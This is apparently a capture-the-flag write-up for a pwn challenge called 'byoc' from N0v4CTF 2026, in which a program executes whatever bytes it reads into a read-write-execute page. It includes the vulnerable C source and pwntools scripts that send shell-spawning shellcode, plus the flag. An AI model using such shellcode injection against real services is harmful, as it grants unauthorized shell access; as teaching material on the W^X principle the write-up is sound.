---
title: byoc
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  "Bring your own code." The binary hands you an RWX mapping and jumps into it. There is no memory-corruption puzzle: the challenge is to write shellcode the program will execute immediately.
summary: N0v4CTF 2026 · RWX mapping, shellcode runs as handed over
solver: w6rst
files:
  - byoc
  - chall.c
checksec:
  relro: Full
  canary: false
  nx: true
  pie: true
  rpath: none
  runpath: none
  fortify: false
---

## 1. Initial Analysis

```c
#include <sys/mman.h>
#include <unistd.h>

int main(void) {
    void *code = mmap(NULL, 200, PROT_READ | PROT_WRITE | PROT_EXEC,
                      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    write(STDOUT_FILENO, "> ", 2);
    read(STDIN_FILENO, code, 200);
    ((void (*)(void))code)();
}
```

The disassembly matches the source: one `mmap`, one `write` of the prompt, one
`read` of at most 200 bytes, then an indirect call to the buffer.

## 2. Program Analysis

Three properties make this a pure shellcode challenge:

* The page is `PROT_READ | PROT_WRITE | PROT_EXEC`, so no `mprotect` trick or
  ROP is needed.
* `read(0, code, 200)` is binary-safe. Unlike `fgets`, a `0x00` byte is stored
  normally, and unlike `gets`, there is no newline handling. Any shellcode
  bytes are fine.
* Only 200 bytes are accepted. If you send fewer, the rest of the anonymous
  mapping stays zero-filled, so trailing bytes decode as harmless
  `add [rax], al` as long as execution never falls through into them.

`mmap` failing is not checked, but that does not affect the exploit.

## 3. Vulnerability Analysis

There is no classic vulnerability. The program deliberately calls
attacker-supplied data. The "vulnerability" is the missing separation between
data and code: the process takes bytes from the network, marks them
executable, and calls them.

## 4. Exploitation Strategy

Send `execve("/bin/sh", NULL, NULL)` and interact with the resulting shell.
pwntools' `shellcraft.sh()` fits comfortably in the 200-byte budget and avoids
null bytes, which matters only if a length-limited `strcpy` were involved — it
is not, but clean shellcode is still convenient.

If the flag file were readable directly, an `open`/`read`/`write` payload also
fits, but a shell is simpler and lets you explore the container.

## 5. Exploit Development

The payload is a single `send` of the assembled shellcode. Nothing must follow
it in the same packet: the program performs exactly one `read`, and appending
`cat flag.txt` to the shellcode would turn that text into instructions.

```python
from pwn import *

context.arch = 'amd64'

io = process('./byoc')
io.recvuntil(b'> ')
io.send(asm(shellcraft.sh()))
io.interactive()
```

Against the remote service the same two lines follow `remote(host, port)`.

## 6. Final Exploit

```python title="exploit.py"
from pwn import *

def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:
        return process([exe] + argv, *a, **kw)

gdbscript = '''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''.format(**locals())

exe = './byoc'
elf = context.binary = ELF(exe, checksec=False)
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

def logleak(name, val):  log.success(name+' = %#x' % val)
def loglibc(): log.success('libc addr = %#x' % libc.address)
def logpie(): log.success('pie addr = %#x' % elf.address)
def sa(delim,data): return io.sendafter(delim,data)
def sla(delim,line): return io.sendlineafter(delim,line)
def sl(line): return io.sendline(line)


# ===========================================================
#                    EXPLOIT GOES HERE
# ===========================================================

# Lib-C library, can use pwninit/patchelf to patch binary
# libc = ELF("./libc.so.6")
# ld = ELF("./ld-2.27.so")

offset = 72

io = start()

io.send(asm(shellcraft.sh()))

io.interactive()
#NVR{br1ng_y0ur_0wn_c0d3_t0_sh3ll}
```

## 7. Conclusion

A direct illustration of the W^X principle. The binary grants write, read and
execute on the same page, then calls it. Any shellcode works, the only
constraints being the 200-byte limit and the fact that the program performs a
single read before jumping. The one operational trap is sending commands in
the same packet as the shellcode: they become part of the instruction stream,
so send them only after the shell is up.

## Related

- [[Stack Overflow Basics]]
- [[Pwn-Index]]
